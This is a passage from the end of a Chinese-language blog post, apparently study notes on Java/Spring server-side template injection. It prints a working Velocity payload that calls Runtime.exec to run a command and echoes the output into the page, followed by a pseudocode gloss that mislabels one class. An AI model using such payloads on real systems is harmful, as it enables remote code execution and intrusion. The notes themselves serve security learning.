mergr方法触发的流程和这个差不多，就不再具体分析了，有兴趣的可以自己去看看

#### 有回显的Payload

我们知道其实该SSTI最后达到的效果就是任意代码执行，最后被渲染的地方会被替换为 代码所返回的值，那么我们就可以构造有回显的payload

```java
#set($x='')+#set($rt=$x.class.forName('java.lang.Runtime'))+#set($chr=$x.class.forName('java.lang.Character'))+#set($str=$x.class.forName('java.lang.String'))+#set($ex=$rt.getRuntime().exec('id'))+$ex.waitFor()+#set($out=$ex.getInputStream())+#foreach($i+in+[1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end
```

```java
rt = java.lang.Runtime.class
chr = java.lang.String
ex = java.lang.Runtime.getRuntime().exec("id")
ex.waitFor()
// 循环读取输出
```

## 小结

感觉确实比较难，学习SSTI的同时，也将Spring一些底层部分简单学习了一下，也算是为后面Spring内存马的学习做一些简单的铺垫吧

[# SSTI](/tags/SSTI/)

[更新一篇
**Groovy脚本执行**](/2025/08/04/Groovy%E8%84%9A%E6%9C%AC%E6%89%A7%E8%A1%8C/)
[更早一篇
**Java反序列化Gadget探测**](/2025/07/30/Java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96Gadget%E6%8E%A2%E6%B5%8B/)
